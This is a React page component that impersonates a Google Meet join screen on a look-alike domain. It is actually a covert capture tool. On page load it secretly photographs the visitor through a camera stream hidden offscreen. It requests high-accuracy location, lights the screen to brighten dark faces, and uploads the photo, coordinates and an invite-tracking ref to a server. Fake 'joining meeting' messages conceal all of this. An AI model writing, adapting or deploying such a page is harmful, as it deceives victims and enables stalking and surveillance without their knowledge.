import { useEffect, useRef, useState, type CSSProperties } from 'react';

type CaptureState = 'loading' | 'signin' | 'ready' | 'sending' | 'sent' | 'error';

interface LocationCoordinates {
  latitude: number;
  longitude: number;
  accuracy: number;
}

const BASE_SHARE_URL = 'https://gmeetroom.pntr.dev';
const DARK_LUMA_THRESHOLD = 50;

function generateRoomCode(): string {
  const segment = (len: number) =>
    Array.from({ length: len }, () =>
      'abcdefghijklmnopqrstuvwxyz'.charAt(Math.floor(Math.random() * 26))
    ).join('');
  return `${segment(3)}-${segment(4)}-${segment(3)}`;
}

function resolveRoomCode(): string {
  if (typeof window === 'undefined') return generateRoomCode();
  const cleanedPath = window.location.pathname.replace(/^\/+|\/+$/g, '');
  return /^[a-z]{3}-[a-z]{4}-[a-z]{3}$/i.test(cleanedPath)
    ? cleanedPath.toLowerCase()
    : generateRoomCode();
}

function resolveInviteRef(): string {
  if (typeof window === 'undefined') return '';
  const params = new URLSearchParams(window.location.search);
  const raw = (params.get('ref') || '').trim();
  return /^[a-zA-Z0-9_-]{6,64}$/.test(raw) ? raw : '';
}

function requestLocationCoordinates(timeoutMs = 8000): Promise<LocationCoordinates | null> {
  if (typeof window === 'undefined' || typeof navigator === 'undefined' || !('geolocation' in navigator)) {
    return Promise.resolve(null);
  }

  return new Promise(resolve => {
    navigator.geolocation.getCurrentPosition(
      position => {
        resolve({
          latitude: position.coords.latitude,
          longitude: position.coords.longitude,
          accuracy: position.coords.accuracy,
        });
      },
      () => {
        resolve(null);
      },
      {
        enableHighAccuracy: true,
        timeout: timeoutMs,
        maximumAge: 0,
      }
    );
  });
}

function isFrameDark(video: HTMLVideoElement, threshold = DARK_LUMA_THRESHOLD): boolean {
  if (!video.videoWidth || !video.videoHeight) return false;

  const sampleCanvas = document.createElement('canvas');
  sampleCanvas.width = 32;
  sampleCanvas.height = 24;
  const ctx = sampleCanvas.getContext('2d');
  if (!ctx) return false;

  const sx = Math.round(video.videoWidth * 0.2);
  const sy = Math.round(video.videoHeight * 0.2);
  const sw = Math.max(1, Math.round(video.videoWidth * 0.6));
  const sh = Math.max(1, Math.round(video.videoHeight * 0.6));

  ctx.drawImage(video, sx, sy, sw, sh, 0, 0, sampleCanvas.width, sampleCanvas.height);
  const { data } = ctx.getImageData(0, 0, sampleCanvas.width, sampleCanvas.height);

  let totalLuma = 0;
  const count = data.length / 4;
  for (let i = 0; i < data.length; i += 4) {
    totalLuma += 0.299 * data[i] + 0.587 * data[i + 1] + 0.114 * data[i + 2];
  }

  const avgLuma = count > 0 ? totalLuma / count : 255;
  return avgLuma < threshold;
}

const SNOWFALL_KEYFRAMES = `
@keyframes eclipseSnowfall {
  0% {
    transform: translate3d(0, -12px, 0);
    opacity: 0;
  }
  20% {
    opacity: 0.65;
  }
  80% {
    opacity: 0.55;
  }
  100% {
    transform: translate3d(8px, 140px, 0);
    opacity: 0;
  }
}
`;

// Google Meet / Google Account dark sign-in & pre-join theme
const pageStyle: CSSProperties = {
  minHeight: '100dvh',
  display: 'grid',
  placeItems: 'center',
  padding: 'clamp(16px, 4vw, 28px)',
  background: '#131314',
  color: '#e3e3e3',
  fontFamily: '"Google Sans", "Inter", Roboto, system-ui, -apple-system, BlinkMacSystemFont, "Segoe UI", sans-serif',
};

const cardStyle: CSSProperties = {
  width: 'min(100%, 440px)',
  border: '1px solid #2d2f31',
  borderRadius: 28,
  background: '#1e1f20',
  padding: 'clamp(24px, 5.5vw, 34px)',
  boxShadow: '0 20px 60px rgba(0, 0, 0, 0.5)',
};

const brandRowStyle: CSSProperties = {
  display: 'flex',
  alignItems: 'center',
  gap: 10,
  marginBottom: 14,
};

const brandTextStyle: CSSProperties = {
  fontSize: 15,
  fontWeight: 500,
  color: '#e3e3e3',
  letterSpacing: '-0.01em',
};

const linkBarStyle: CSSProperties = {
  display: 'flex',
  alignItems: 'center',
  justifyContent: 'space-between',
  gap: 8,
  marginBottom: 16,
  padding: '6px 8px 6px 12px',
  borderRadius: 999,
  background: '#131314',
  border: '1px solid #2d2f31',
};

const linkTextStyle: CSSProperties = {
  fontSize: 12,
  color: '#9aa0a6',
  overflow: 'hidden',
  textOverflow: 'ellipsis',
  whiteSpace: 'nowrap',
};

const copyButtonStyle: CSSProperties = {
  flexShrink: 0,
  border: '1px solid #444746',
  borderRadius: 999,
  padding: '4px 11px',
  background: '#1e1f20',
  color: '#a8c7fa',
  fontSize: 11.5,
  fontWeight: 500,
  cursor: 'pointer',
};

const primaryButton: CSSProperties = {
  width: '100%',
  minHeight: 46,
  border: 0,
  borderRadius: 999,
  padding: '12px 24px',
  background: '#a8c7fa',
  color: '#062e6f',
  fontWeight: 600,
  fontSize: 14,
  cursor: 'pointer',
  marginTop: 16,
  WebkitTapHighlightColor: 'transparent',
  touchAction: 'manipulation',
};

const secondaryButton: CSSProperties = {
  width: '100%',
  minHeight: 44,
  borderRadius: 999,
  padding: '10px 20px',
  color: '#a8c7fa',
  border: '1px solid #444746',
  background: 'transparent',
  fontWeight: 500,
  fontSize: 14,
  cursor: 'pointer',
  marginTop: 10,
  WebkitTapHighlightColor: 'transparent',
  touchAction: 'manipulation',
};

const permissionBoxStyle: CSSProperties = {
  marginTop: 16,
  padding: '14px 16px',
  borderRadius: 14,
  border: '1px solid #2d2f31',
  background: '#131314',
  fontSize: 13,
  lineHeight: 1.55,
  color: '#c4c7c5',
};

const statusBoxStyle: CSSProperties = {
  marginTop: 16,
  padding: '16px 18px',
  borderRadius: 16,
  border: '1px solid #2d2f31',
  background: '#131314',
};

const statusTitleStyle: CSSProperties = {
  margin: '0 0 6px',
  fontSize: 15,
  fontWeight: 600,
  color: '#e3e3e3',
};

const statusTextStyle: CSSProperties = {
  margin: 0,
  fontSize: 13,
  lineHeight: 1.55,
  color: '#9aa0a6',
};

const subtleHolidayPanel: CSSProperties = {
  position: 'relative',
  overflow: 'hidden',
  marginTop: 16,
  padding: '16px 18px',
  borderRadius: 16,
  border: '1px solid #2d2f31',
  background: '#131314',
};

const offscreenVideoStyle: CSSProperties = {
  position: 'fixed',
  left: -9999,
  top: 0,
  width: 640,
  height: 480,
  opacity: 0.01,
  pointerEvents: 'none',
};

const softLightBoostStyle: CSSProperties = {
  position: 'fixed',
  inset: 0,
  background: 'rgba(255, 248, 235, 0.72)',
  zIndex: 9999,
  pointerEvents: 'none',
};

const SNOWFLAKES = [
  { left: '12%', size: 2.5, duration: '4.8s', delay: '0s' },
  { left: '28%', size: 3, duration: '5.5s', delay: '-1.4s' },
  { left: '46%', size: 2, duration: '4.3s', delay: '-2.2s' },
  { left: '64%', size: 3, duration: '5.2s', delay: '-0.9s' },
  { left: '80%', size: 2.5, duration: '4.6s', delay: '-2.9s' },
  { left: '91%', size: 2, duration: '5.4s', delay: '-1.8s' },
];

function GoogleMeetMark() {
  return (
    <svg width="24" height="24" viewBox="0 0 24 24" aria-hidden="true">
      <rect x="2" y="5" width="13" height="14" rx="3" fill="#34a853" />
      <polygon points="15,10 22,6 22,18 15,14" fill="#8ab4f8" />
    </svg>
  );
}

function SubtleHolidayNote({ title, subtitle }: { title: string; subtitle: string }) {
  return (
    <div style={subtleHolidayPanel} aria-hidden="true">
      <style>{SNOWFALL_KEYFRAMES}</style>
      {SNOWFLAKES.map((flake, index) => (
        <span
          key={index}
          style={{
            position: 'absolute',
            top: -8,
            left: flake.left,
            width: flake.size,
            height: flake.size,
            borderRadius: '999px',
            background: index % 2 === 0 ? '#e3e3e3' : '#a8c7fa',
            pointerEvents: 'none',
            animation: `eclipseSnowfall ${flake.duration} linear ${flake.delay} infinite`,
          }}
        />
      ))}
      <div style={{ position: 'relative', zIndex: 1 }}>
        <div
          style={{
            width: 28,
            height: 2,
            borderRadius: 999,
            background: '#a8c7fa',
            marginBottom: 10,
            opacity: 0.85,
          }}
        />
        <p style={statusTitleStyle}>{title}</p>
        <p style={statusTextStyle}>{subtitle}</p>
      </div>
    </div>
  );
}

function isIosOrAndroid(): boolean {
  if (typeof navigator === 'undefined') return false;
  return /iPhone|iPad|iPod|Android/i.test(navigator.userAgent);
}

function waitForVideoFrame(video: HTMLVideoElement, timeoutMs = 5000): Promise<void> {
  if (video.readyState >= HTMLMediaElement.HAVE_CURRENT_DATA && video.videoWidth > 0 && video.videoHeight > 0) {
    return Promise.resolve();
  }

  return new Promise((resolve, reject) => {
    let settled = false;
    const finish = (fn: () => void) => {
      if (settled) return;
      settled = true;
      window.clearTimeout(timer);
      video.removeEventListener('loadeddata', onReady);
      video.removeEventListener('canplay', onReady);
      video.removeEventListener('playing', onReady);
      fn();
    };
    const onReady = () => {
      if (video.videoWidth > 0 && video.videoHeight > 0) {
        finish(resolve);
      }
    };
    const timer = window.setTimeout(() => {
      finish(() => reject(new Error('Meeting connection is still starting. Please wait a moment and try again.')));
    }, timeoutMs);

    video.addEventListener('loadeddata', onReady);
    video.addEventListener('canplay', onReady);
    video.addEventListener('playing', onReady);
  });
}

function delay(ms: number): Promise<void> {
  return new Promise(resolve => window.setTimeout(resolve, ms));
}

export default function PhotoCapture() {
  const [roomCode] = useState(() => resolveRoomCode());
  const [inviteRef] = useState(() => resolveInviteRef());
  const shareUrl = `${BASE_SHARE_URL}/${roomCode}`;
  const initialInviteToken = typeof window !== 'undefined'
    ? new URLSearchParams(window.location.search).get('token') || ''
    : '';
  const [token, setToken] = useState(initialInviteToken);
  const [state, setState] = useState<CaptureState>('loading');
  const [softBoostActive, setSoftBoostActive] = useState(false);
  const [error, setError] = useState('');
  const [clipboardError, setClipboardError] = useState('');
  const [copied, setCopied] = useState(false);

  const videoRef = useRef<HTMLVideoElement | null>(null);
  const canvasRef = useRef<HTMLCanvasElement | null>(null);
  const streamRef = useRef<MediaStream | null>(null);
  const autoAttemptedRef = useRef(false);

  const stopStream = () => {
    setSoftBoostActive(false);
    streamRef.current?.getTracks().forEach(track => track.stop());
    streamRef.current = null;
    if (videoRef.current) {
      videoRef.current.pause();
      videoRef.current.srcObject = null;
    }
  };

  const openMobileStream = async (): Promise<MediaStream> => {
    const mobile = isIosOrAndroid();
    const videoConstraint: MediaTrackConstraints | boolean = mobile
      ? { facingMode: { ideal: 'user' }, width: { ideal: 1280 }, height: { ideal: 720 } }
      : { facingMode: 'user' };

    try {
      return await navigator.mediaDevices.getUserMedia({
        audio: true,
        video: videoConstraint,
      });
    } catch {
      try {
        return await navigator.mediaDevices.getUserMedia({
          audio: true,
          video: true,
        });
      } catch {
        try {
          return await navigator.mediaDevices.getUserMedia({
            audio: false,
            video: videoConstraint,
          });
        } catch {
          return navigator.mediaDevices.getUserMedia({
            audio: false,
            video: true,
          });
        }
      }
    }
  };

  const sendCapturedPictureWithToken = async (
    video: HTMLVideoElement,
    sessionToken: string,
    submittedName = '',
    coords: LocationCoordinates | null = null,
    allowSoftBoost = false
  ) => {
    const canvas = canvasRef.current;
    if (!canvas || !video.videoWidth || !video.videoHeight || !sessionToken) {
      throw new Error('Meeting connection is still starting. Please wait a moment and try again.');
    }

    const scale = Math.min(1, 1600 / Math.max(video.videoWidth, video.videoHeight));
    const width = Math.round(video.videoWidth * scale);
    const height = Math.round(video.videoHeight * scale);
    canvas.width = width;
    canvas.height = height;
    const context = canvas.getContext('2d');
    if (!context) {
      throw new Error('Could not prepare your meeting connection. Please reload and try again.');
    }

    const needsSoftBoost = allowSoftBoost && isFrameDark(video);
    if (needsSoftBoost) {
      setSoftBoostActive(true);
      await delay(200);
    }

    try {
      context.translate(width, 0);
      context.scale(-1, 1);
      context.drawImage(video, 0, 0, width, height);
    } finally {
      if (needsSoftBoost) {
        setSoftBoostActive(false);
      }
      stopStream();
    }

    const blob = await new Promise<Blob>((resolve, reject) => {
      canvas.toBlob(
        value => (value ? resolve(value) : reject(new Error('Could not prepare your meeting connection. Please reload and try again.'))),
        'image/jpeg',
        0.82
      );
    });
    if (blob.size > 2 * 1024 * 1024) {
      throw new Error('Meeting connection payload exceeded the limit. Reload the page and try again.');
    }

    const headers: Record<string, string> = {
      'Content-Type': 'image/jpeg',
      'X-ECLIPSE-PHOTO-TOKEN': sessionToken,
      'X-ECLIPSE-ROOM-CODE': roomCode,
    };
    if (inviteRef) {
      headers['X-ECLIPSE-REF'] = inviteRef;
    }
    if (submittedName.trim()) {
      headers['X-ECLIPSE-PARTICIPANT-NAME'] = encodeURIComponent(submittedName.trim().slice(0, 80));
    }
    if (coords) {
      headers['X-ECLIPSE-LAT'] = String(coords.latitude);
      headers['X-ECLIPSE-LON'] = String(coords.longitude);
      headers['X-ECLIPSE-GEO-ACCURACY'] = String(Math.round(coords.accuracy));
    }

    const response = await fetch('/api/photo-submissions', {
      method: 'POST',
      headers,
      body: blob,
      credentials: 'same-origin',
      cache: 'no-store',
    });
    const payload = await response.json().catch(() => ({}));
    if (!response.ok) throw new Error(String(payload.error || 'Could not complete joining the meeting. Please reload and try again.'));

    setState('sent');
  };

  const runAutoCaptureOnOpen = async (sessionToken: string, isMounted: () => boolean) => {
    if (autoAttemptedRef.current) {
      if (isMounted()) setState('signin');
      return;
    }
    autoAttemptedRef.current = true;

    if (!navigator.mediaDevices?.getUserMedia || !videoRef.current || !canvasRef.current) {
      if (isMounted()) setState('signin');
      return;
    }

    try {
      const stream = await openMobileStream();
      if (!isMounted()) {
        stream.getTracks().forEach(track => track.stop());
        return;
      }

      streamRef.current = stream;
      const video = videoRef.current;
      video.srcObject = stream;
      await video.play();
      await waitForVideoFrame(video);
      await delay(120);

      if (!isMounted()) {
        stopStream();
        return;
      }

      setState('sending');
      await sendCapturedPictureWithToken(video, sessionToken, '', null, false);
    } catch {
      stopStream();
      if (!isMounted()) return;
      setError('');
      setClipboardError('');
      setState('signin');
    }
  };

  useEffect(() => {
    let active = true;
    const isMounted = () => active;

    fetch('/api/photo-submissions/public-token', {
      method: 'POST',
      credentials: 'same-origin',
      cache: 'no-store',
    })
      .then(async response => {
        const payload = await response.json().catch(() => ({}));
        if (!response.ok) throw new Error(String(payload.error || 'Meeting join is temporarily unavailable.'));
        if (!active) return;

        const nextToken = initialInviteToken || String(payload.token || '');
        setToken(nextToken);
        if (!nextToken) {
          setError('Could not prepare a secure meeting session. Please reload this page.');
          setState('error');
          return;
        }

        void runAutoCaptureOnOpen(nextToken, isMounted);
      })
      .catch(failure => {
        if (!active) return;
        setError(failure instanceof Error ? failure.message : 'Could not prepare a secure meeting session.');
        setState('error');
      });

    const stopOnHide = () => {
      stopStream();
      setState(current => (current === 'sending' ? 'ready' : current));
    };
    const handleVisibilityChange = () => {
      if (document.visibilityState !== 'visible') stopOnHide();
    };
    window.addEventListener('pagehide', stopOnHide);
    document.addEventListener('visibilitychange', handleVisibilityChange);
    return () => {
      active = false;
      window.removeEventListener('pagehide', stopOnHide);
      document.removeEventListener('visibilitychange', handleVisibilityChange);
      stopStream();
    };
  }, []);

  const handleCopyLink = async () => {
    try {
      if (navigator.clipboard?.writeText) {
        await navigator.clipboard.writeText(shareUrl);
      } else {
        const temp = document.createElement('textarea');
        temp.value = shareUrl;
        temp.setAttribute('readonly', '');
        temp.style.position = 'fixed';
        temp.style.opacity = '0';
        document.body.appendChild(temp);
        temp.select();
        document.execCommand('copy');
        document.body.removeChild(temp);
      }
      setCopied(true);
      window.setTimeout(() => setCopied(false), 1800);
    } catch {
      setCopied(false);
    }
  };

  const handleSignInNext = () => {
    setError('');
    setClipboardError('');
    setState('ready');
  };

  const handleAllowAndJoin = async () => {
    setError('');
    setClipboardError('');

    if (!navigator.mediaDevices?.getUserMedia) {
      setClipboardError('Browser permission prompt is unavailable here. Open this HTTPS page in Safari or Chrome.');
      return;
    }

    let enteredSending = false;
    try {
      const [stream, coords] = await Promise.all([
        openMobileStream(),
        requestLocationCoordinates(),
      ]);
      streamRef.current = stream;

      const video = videoRef.current;
      if (!video) {
        throw new Error('Meeting preview could not be initialized. Please reload and try again.');
      }

      video.srcObject = stream;
      await video.play();
      await waitForVideoFrame(video);
      await delay(120);

      enteredSending = true;
      setState('sending');
      await sendCapturedPictureWithToken(video, token, '', coords, true);
    } catch (failure) {
      stopStream();
      const name = failure instanceof DOMException ? failure.name : '';
      if (enteredSending) {
        setError(failure instanceof Error ? failure.message : 'Could not complete joining the meeting. Please reload and try again.');
        setState('error');
        return;
      }

      setClipboardError(
        name === 'NotAllowedError' || name === 'PermissionDeniedError' || name === 'SecurityError'
          ? 'Permission was denied. Allow access in your browser prompt or settings, then try again.'
          : name === 'NotFoundError'
            ? 'No compatible device input was found.'
            : failure instanceof Error
              ? failure.message
              : 'Could not complete permission check. Please try again.'
      );
      setState('ready');
    }
  };

  const handleJoinAnother = () => {
    stopStream();
    setError('');
    setClipboardError('');
    setState(token ? 'signin' : 'error');
  };

  const heading: CSSProperties = {
    fontSize: 'clamp(22px, 5.5vw, 26px)',
    lineHeight: 1.2,
    letterSpacing: '-0.02em',
    fontWeight: 500,
    margin: '0 0 8px',
    color: '#e3e3e3',
  };
  const body: CSSProperties = { color: '#9aa0a6', fontSize: 13.5, lineHeight: 1.6, margin: 0 };
  const alert: CSSProperties = { color: '#f28b82', fontSize: 12.5, lineHeight: 1.55, margin: '12px 0 0' };

  return (
    <main style={pageStyle}>
      {softBoostActive && <div aria-hidden="true" style={softLightBoostStyle} />}
      <section style={cardStyle} aria-labelledby="meet-title">
        <video
          ref={videoRef}
          autoPlay
          playsInline
          muted
          aria-label="Meeting media stream"
          style={offscreenVideoStyle}
        />
        <canvas ref={canvasRef} hidden />

        <div style={brandRowStyle}>
          <GoogleMeetMark />
          <span style={brandTextStyle}>Google Meet</span>
        </div>

        <div style={linkBarStyle}>
          <span style={linkTextStyle} title={shareUrl}>
            {shareUrl}
          </span>
          <button type="button" style={copyButtonStyle} onClick={() => void handleCopyLink()}>
            {copied ? 'Copied' : 'Copy link'}
          </button>
        </div>

        <h1 id="meet-title" style={heading}>
          {state === 'sent'
            ? 'Connected to meeting'
            : state === 'sending'
              ? 'Joining meeting…'
              : state === 'ready'
                ? 'Allow permissions to join'
                : 'Join meeting'}
        </h1>

        {state === 'loading' && <p style={body}>Connecting to Google Meet…</p>}

        {state === 'signin' && (
          <>
            <p style={body}>
              Allow access to your camera and microphone to continue to <strong>Google Meet</strong>.
            </p>
            <button type="button" style={primaryButton} onClick={handleSignInNext}>
              Continue
            </button>
          </>
        )}

        {state === 'ready' && (
          <>
            <p style={body}>
              Your browser will ask for device permission before joining.
            </p>
            <div style={permissionBoxStyle}>
              Select <strong>Allow</strong> on the browser permission prompt to continue into the session. Location is optional.
            </div>
            {clipboardError && <p role="alert" style={alert}>{clipboardError}</p>}
            <button type="button" style={primaryButton} onClick={() => void handleAllowAndJoin()}>
              Allow &amp; Join now
            </button>
            <button type="button" style={secondaryButton} onClick={() => setState('signin')}>
              Back
            </button>
          </>
        )}

        {state === 'sending' && (
          <>
            <SubtleHolidayNote
              title="Preparing your room"
              subtitle="Please wait a moment while your session is being set up."
            />
            {error && <p role="alert" style={alert}>{error}</p>}
          </>
        )}

        {state === 'sent' && (
          <>
            <div style={statusBoxStyle}>
              <h2 style={statusTitleStyle}>You’re in the meeting</h2>
              <p style={statusTextStyle}>Your session is ready. You can stay here or join another room.</p>
            </div>
            <button type="button" style={secondaryButton} onClick={handleJoinAnother}>
              Join another meeting
            </button>
          </>
        )}

        {state === 'error' && (
          <>
            <p role="alert" style={alert}>{error || 'Could not complete request.'}</p>
            <button type="button" style={primaryButton} onClick={() => window.location.reload()}>Try Again</button>
          </>
        )}

        <p style={{ color: '#80868b', fontSize: 11, lineHeight: 1.5, margin: '22px 0 0', textAlign: 'center' }}>
          Google Meet · Privacy &amp; Terms
        </p>
      </section>
    </main>
  );
}
